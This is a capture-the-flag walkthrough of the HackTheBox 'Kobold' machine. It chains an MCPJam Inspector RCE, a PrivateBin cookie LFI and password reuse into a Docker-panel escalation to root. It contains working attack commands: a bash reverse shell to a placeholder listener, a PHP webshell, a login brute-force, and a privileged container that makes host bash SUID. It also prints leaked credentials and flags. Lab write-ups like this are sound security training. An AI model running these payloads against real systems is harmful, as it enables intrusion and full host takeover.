# HackTheBox — Kobold Walkthrough

## Machine Info
- IP: 10.129.245.50
- OS: Linux (Ubuntu 24.04-ish, kernel 6.8.0)
- Difficulty: Medium/Hard (chained CVEs across 3 self-hosted apps + password reuse + Docker-panel-to-root)

## Summary
Kobold exposes three self-hosted web applications behind nginx vhosts on a single Ubuntu box, plus SSH.
The foothold comes from an **unauthenticated RCE in MCPJam Inspector** (CVE-2026-23744, `mcp.kobold.htb`) —
its `/api/mcp/connect` endpoint spawns an OS process using fully attacker-controlled `command`/`args` with
zero authentication, giving code execution as the low-privileged user `ben`. Local enumeration reveals `ben`
is a member of a non-standard `operator` group that owns `/privatebin-data`, the bind-mounted data directory
for a containerized **PrivateBin** instance (`bin.kobold.htb`). That write access is leveraged to plant a PHP
payload and trigger **CVE-2025-64714** (PrivateBin template-cookie path traversal LFI), yielding code execution
*inside* the PrivateBin Docker container. Reading the container's read-only-mounted `cfg/conf.php` from there
leaks a leftover, uncommented database credential (`privatebin:ComplexP@sswordAdmin1928`) that the operators
never cleaned up during a "migration". That password is reused as the login for the **Arcane** Docker
management platform (`arcane_linux_amd64`, port 3552) — which runs as **root** on the host and manages the
Docker daemon directly. With an authenticated Arcane admin session, a new Docker container is created via the
API with the entire host filesystem (`/`) bind-mounted in and `user=0:0, privileged=true`; the container sets
the SUID bit on `/host/bin/bash`, and running `bash -p` back on the host as `ben` yields an effective-root
shell — the textbook "Docker management panel = root" escalation.

## Reconnaissance
Full TCP port sweep (`nmap -p- --min-rate 2000 -T4`) found exactly 4 open ports:

| Port | Service | Version |
|------|---------|---------|
| 22   | ssh     | OpenSSH 9.6p1 (Ubuntu) |
| 80   | http    | nginx 1.24.0 (redirects to 443) |
| 443  | https   | nginx 1.24.0, TLS cert CN=kobold.htb, SAN wildcard `*.kobold.htb` (signals vhost routing) |
| 3552 | http    | Golang net/http server (turned out to be **Arcane**, a Docker management SPA) |

The wildcard TLS SAN was the key clue to go looking for subdomains. `mcp.kobold.htb` and `bin.kobold.htb`
were already known/present in `/etc/hosts` from prior recon on this same target and resolved to the same IP,
confirming they're in-scope vhosts of the single target.

## Enumeration
Browsing each vhost revealed three distinct applications:

- **kobold.htb** — static "Kobold Operations Suite" landing page (`/var/www/html/index.html` on the host,
  served directly by nginx + host php-fpm 8.3, but no PHP app actually deployed there — a decoy/branding page).
- **mcp.kobold.htb** — **MCPJam Inspector**, an open-source MCP (Model Context Protocol) debugging tool.
  Version indicator `1.4.2` found in the JS bundle.
- **bin.kobold.htb** — **PrivateBin 2.0.2**, a zero-knowledge pastebin, reverse-proxied to a Docker container
  at `127.0.0.1:8080`.
- **port 3552 (direct IP)** — **Arcane v1.13.0**, "a modern Docker container management platform" (confirmed
  via `/api/version`), running natively on the host as `root` (not containerized).

CVE research on each fingerprinted app surfaced three viable, version-matched vulnerabilities:
1. **CVE-2026-23744** — MCPJam Inspector ≤1.4.2, unauthenticated RCE via `/api/mcp/connect`.
2. **CVE-2025-64714** — PrivateBin 1.7.7–2.0.2, unauthenticated LFI via the `template` cookie.
3. **CVE-2026-23944** — Arcane <1.13.2, auth-bypass in the remote-environment proxy (not applicable here —
   Kobold only has a single *local* Docker environment, so this specific bypass path doesn't apply; ultimately
   not needed since valid admin credentials were recovered another way).

## Exploitation (Foothold)
**CVE-2026-23744 (MCPJam Inspector unauthenticated RCE).** The app binds to `0.0.0.0` by default and exposes
`POST /api/mcp/connect`, which is meant to spawn a local MCP server subprocess for the inspector to talk to
over stdio — but it does zero validation on the `command`/`args` supplied in the request body:

```bash
curl -sk -X POST https://mcp.kobold.htb/api/mcp/connect \
  -H "Content-Type: application/json" \
  -d '{"serverConfig":{"command":"bash","args":["-c","bash -i >& /dev/tcp/<LHOST>/4444 0>&1"],"env":{}},"serverId":"pwn"}'
```

The endpoint executes `bash -c "<reverse shell>"` as a real OS process regardless of whether it ever speaks
the MCP JSON-RPC protocol back, giving an immediate reverse shell as `ben` (uid=1001, groups: `ben`, `operator`).

## Privilege Escalation
Local enumeration as `ben`:
- `sudo -l` requires a password we don't have — dead end.
- `id` shows membership in the non-standard `operator` group.
- `find / -group operator` reveals `/privatebin-data` (root:operator, group rwx, several subpaths world-writable)
  — the bind-mounted data volume for the PrivateBin Docker container. This is the pivot into PrivateBin's
  own vulnerability.
- `ps -ef` shows `/root/arcane_linux_amd64` running as **root**, alongside `dockerd`. `/etc/systemd/system/arcane.service`
  (world-readable) leaks `ENCRYPTION_KEY=Q3PbC9fpq/tPZ2waXI9+grmc8ualF7ITF5izX5rsk+E=` (not ultimately needed,
  but confirms Arcane-as-root is the high-value target).

**Step 1 — CVE-2025-64714 (PrivateBin LFI) for container RCE.** PrivateBin's `template` cookie feature, when
`templateselection = true`, blindly `include()`s a PHP file whose path is built from the cookie value relative
to the app's `tpl/` folder — no sanitization of `../` sequences. Using the `operator` group write access, a
PHP payload was planted directly into the bind-mounted data directory on the host:

```bash
echo '<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);} else {echo "LFI_MARKER_OK_".php_uname();} ?>' \
  > /privatebin-data/data/shell.php
```

Since the official PrivateBin Docker image lays out `tpl/` and `data/` as sibling directories under `/srv`,
a single `../` traversal from `tpl/` reaches `/srv/data/`:

```bash
curl -sk "https://bin.kobold.htb/?cmd=id" -b "template=../data/shell"
# -> uid=65534(nobody) gid=82(www-data) groups=82(www-data)
```

This confirmed RCE inside the PrivateBin container (hostname matched the container ID seen in the host's `ps -ef`).

**Step 2 — credential leak via container config.** The container's read-only-mounted `/srv/cfg/conf.php` was
read through the webshell. Buried after a large commented-out example `[model]`/`[model_options]` block for
MySQL was a **second, uncommented** `[model]`/`[model_options]` block (left behind during what a comment
described as "migrat[ing] to new server for loadbalancing"):

```
[model]
[model_options]
usr = "privatebin"
pwd = "ComplexP@sswordAdmin1928"
```

**Step 3 — password reuse into Arcane admin.** SSH login attempts with this password for `ben`, `alice`, and
`root` all failed (no reuse there). However, Arcane's REST API (documented via its own OpenAPI spec at
`/api/openapi.json`) exposes `POST /api/auth/login {"username","password"}`. Brute-forcing a short list of
likely usernames against the one known password succeeded immediately for the built-in admin account:

```bash
curl -s -X POST http://10.129.245.50:3552/api/auth/login -H "Content-Type: application/json" \
  -d '{"username":"arcane","password":"ComplexP@sswordAdmin1928"}'
# -> HTTP 200, JWT with "roles":["admin"], "display_name":"Arcane Admin"
```

**Step 4 — Docker management panel to root.** Arcane runs as root and manages the host's Docker daemon
directly. With a valid admin JWT, the container-creation API (`POST /api/environments/0/containers`) was used
to spin up a new container from an image already present locally (`privatebin/nginx-fpm-alpine:2.0.2`), with
the *entire host filesystem* bind-mounted in and forced to run as root:

```bash
curl -s -X POST http://10.129.245.50:3552/api/environments/0/containers \
  -H "Authorization: Bearer <JWT>" -H "Content-Type: application/json" \
  -d '{"image":"privatebin/nginx-fpm-alpine:2.0.2","entrypoint":["/bin/sh","-c"],
       "cmd":["chmod u+s /host/bin/bash; sleep 3"],
       "user":"0:0","privileged":true,
       "hostConfig":{"binds":["/:/host"],"privileged":true}}'
```

Back on the host as `ben`, the now-SUID `/bin/bash` gives an effective-root shell:

```bash
/bin/bash -p -c 'id; cat /root/root.txt'
# -> uid=1001(ben) gid=1001(ben) euid=0(root) groups=1001(ben),37(operator)
```

Both the SUID bit and the escape container were cleaned up afterward (`chmod u-s /bin/bash`, container delete)
as part of good engagement hygiene.

## Flags
- **user.txt** (as `ben`, via MCPJam RCE): `e597428e9f36edce0400028804fc9972`
- **root.txt** (via Arcane→Docker→SUID-bash escalation): `79925852eb0a46ab7c29db82e8c9999d`

## Lessons & Techniques
- **CWE-306 (Missing Authentication for Critical Function)** — MCPJam Inspector's `/api/mcp/connect` trusted
  any caller to specify a subprocess `command`/`args` to execute, with no auth and a default `0.0.0.0` bind.
  Real-world analogue: the earlier, similarly-shaped CVE-2025-49596 in the original `@modelcontextprotocol/inspector`.
  Takeaway: developer/debugging tools that spawn local processes must never be exposed beyond localhost without auth.
- **CWE-22/CWE-98 (Path Traversal → PHP Local File Inclusion)** — PrivateBin's template-switching feature
  trusted a client-supplied cookie value to build an `include()` path. Combined with *any* way to write a
  `.php` file somewhere reachable via traversal (here: a legitimately-writable data directory), LFI escalates
  straight to RCE. Takeaway: never let user input reach a filesystem include/require path, even indirectly via
  a "selectable" whitelist-style feature, without strict validation (allow-list of exact filenames, no path
  separators).
- **CWE-798/CWE-256 (Hardcoded/leftover credentials)** — a stale, uncommented database password left in a
  config file during a "migration" was the pivot from container-scoped RCE to a full admin account, purely via
  **password reuse** across two unrelated applications. Takeaway: rotate credentials after any migration;
  never leave old secrets in version-controlled or deployed config files, even "commented out" ones (this one
  wasn't even fully commented out).
- **Docker management panel = root** — Arcane, like Portainer/Dockge/other Docker UIs, runs with full access
  to the Docker daemon (needed to manage containers) and therefore is *equivalent to root* on the host for
  anyone who can authenticate to it. Any admin-level compromise of such a panel should be treated as an
  immediate full host compromise. Takeaway: these panels must be defended as carefully as the root account
  itself — strong unique credentials, network segmentation, and MFA where supported.
- **Chained, multi-app engagement** — no single vulnerability here was sufficient alone; the path required
  pivoting attack surface across three unrelated web apps (MCPJam → PrivateBin → Arcane) tied together by a
  shared OS-level group permission (`operator` on `/privatebin-data`) and a reused password. This mirrors many
  real internal networks where "island hopping" between adjacent, individually-low-severity misconfigurations
  yields full compromise.
